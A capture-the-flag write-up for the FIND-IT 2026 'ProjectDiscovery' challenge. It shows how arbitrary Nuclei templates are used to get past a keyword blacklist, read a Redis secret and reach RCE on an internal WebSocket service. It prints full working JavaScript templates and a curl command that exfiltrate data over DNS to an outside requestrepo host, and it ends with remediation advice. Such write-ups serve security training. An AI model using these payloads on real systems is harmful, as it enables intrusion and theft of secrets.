# ProjectDiscovery

| Field | Details |
| :--- | :--- |
| **Event** | FIND-IT 2026 (Final) |
| **Category** | Misc (Web Exploitation) |
| **Vulnerability** | Arbitrary Nuclei Template Execution, Blacklist Bypass, DNS Exfiltration, RCE |
| **Tools** | Nuclei, JavaScript template, Redis, RequestRepo |

## Overview
The web app accepts a URL and a YAML template, then executes them with Nuclei. Since templates are arbitrary, Nuclei JavaScript can access the network, bypass the blacklist via string concatenation, retrieve a `secret` from Redis, and finally exploit an RCE on an internal WebSocket service, exfiltrating the flag over DNS.

## Reconnaissance & Analysis
The challenge source code is provided:

![Challenge source code](./assets/01.png)

There are 2 containers: `app` and `db`. The `db` container runs Redis and a proxy. From `main.py`:

![main.py analysis](./assets/02.png)

The web app takes 2 inputs, a `url` and a YAML `template`, stores them in `/tmp/`, and executes them with Nuclei:

![URL and template input](./assets/03.png)

This is the *arbitrary nuclei template* flaw: we may execute our own Nuclei template, but a blacklist blocks words like `host, port, tcp, udp, network, redis`. Network interaction requires exactly those keywords, but Nuclei supports JavaScript, so they can be assembled through string concatenation, e.g. `"t" + "c" + "p"`:

![Blacklist and concatenation bypass](./assets/04.png)

Nuclei's output is not shown on the page (only "Done"), so an **Out-of-Band (OOB)** channel via RequestRepo is needed. Since firewalls usually restrict outbound TCP/HTTP, **DNS exfiltration** is used.

An **RCE** path requiring a `secret` was also identified:

![RCE section](./assets/05.png)

## Exploitation

Step 1: retrieve `secret` from Redis (`db:6379`) using a JavaScript template. The connection is raw TCP, so commands use the RESP (REdis Serialization Protocol) format:

```yaml
id: get-secret-dns
info:
  name: get-secret
  author: f
  severity: info
javascript:
  - code: |
      var net = require("nuclei/net");
      var target = "d" + "b:6379";
      var conn = net.Open("t" + "c" + "p", target);
      conn.Send("*2\r\n$3\r\nGET\r\n$6\r\nsecret\r\n*1\r\n$4\r\nQUIT\r\n");
      var resp = conn.RecvString();
      var respStr = String(resp);
      conn.Close();
      var parts = respStr.split("\r\n");
      var secret = "notfound";
      if (parts[1] !== undefined) {
          secret = parts[1];
      }
      secret = secret.replace(/[^a-zA-Z0-9-]/g, "");
      var dnsDomain = secret + ".s1hwvugk.requestrepo.com";
      try {
          var exfil = net.Open("t" + "c" + "p", dnsDomain + ":80");
          exfil.Close();
      } catch(e) {
      }
```

How RESP works in the payload: `*2` means 2 arguments (`GET` and `secret`); `$3\r\nGET\r\n` means the first argument is 3 characters long; `$6\r\nsecret\r\n` means the second is 6 characters long; `QUIT` closes the connection after Redis replies. The Redis reply is cast to a string and used to exfiltrate the secret through a DNS subdomain.

Recovered secret: `38f12b724df0752fff8f51785a677e1f`.

![Secret extraction](./assets/06.png)

Step 2: use the secret for RCE over the WebSocket at `127.0.0.1:8765`:

```yaml
id: ws-flag-js
info:
  name: get-flag
  author: f
  severity: info
javascript:
  - code: |
      var net = require("nuclei/net");
      var conn = net.Open("t" + "c" + "p", "127.0.0.1:8765");
      var handshake = "GET / HTTP/1.1\r\n" +
                      "H" + "ost: 127.0.0.1:8765\r\n" +
                      "Upgrade: websocket\r\n" +
                      "Connection: Upgrade\r\n" +
                      "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n" +
                      "Sec-WebSocket-Version: 13\r\n\r\n";
      conn.Send(handshake);
      conn.Recv(1024);
      var secret = "38f12b724df0752fff8f51785a677e1f";
      var cmd = "/readflag 2>&1 | base64 -w0 | tr -d = | tr +/ -_ | fold -w 50 | xargs -I {} curl -m 3 http://{}.s1hwvugk.requestrepo.com";
      var payload = '{"secret":"' + secret + '","cmd":"' + cmd + '"}';
      var hexFrame = "81"; // 0x81 = FIN bit set + Text Frame
      var len = payload.length;
      if (len < 126) {
          hexFrame += (128 + len).toString(16);
      } else {
          hexFrame += "fe"; // 128 (Mask) + 126 (Extended Length)
          var hexLen = len.toString(16);
          while(hexLen.length < 4) hexLen = "0" + hexLen;
          hexFrame += hexLen;
      }
      hexFrame += "00000000";
      for (var i = 0; i < len; i++) {
          var hexChar = payload.charCodeAt(i).toString(16);
          if (hexChar.length == 1) hexChar = "0" + hexChar;
          hexFrame += hexChar;
      }
      conn.SendHex(hexFrame);
      conn.Recv(1024);
      conn.Close();
```

The command reads the flag, base64-encodes it, splits it into 50-character chunks to stay under the DNS label limit, and sends them through `curl` to RequestRepo subdomains. The WebSocket frame is forged with simple hex math (XOR-0 masking) so the Python server processes the RCE payload:

![Websocket payload](./assets/07.png)

Captured DNS data:

```text
RmluZElUQ1RGe2Y2OTBlOWUyNTNhMTZjYTY2MDVhNjg5YmNjNDBhZTIwfQ
```

After base64 decoding:

![Decoded result](./assets/08.png)

## Remediation

- **Never execute user-supplied templates**: if the feature is required, restrict templates to a reviewed allowlist, or run them in an isolated sandbox without network access.
- **A blacklist is not a security control**: blocked keywords are easy to bypass with string concatenation. Use a strict parser/schema instead of word matching.
- **Network isolation**: run internal services (Redis, WebSocket) in a separate network segment with strong authentication, and restrict egress to prevent DNS exfiltration.
- **Do not store secrets in Redis unprotected**: use Redis ACLs, a password, and bind to localhost only.

## Flag

```text
FindITCTF{f690e9e253a16ca6605a689bcc40ae20}
```
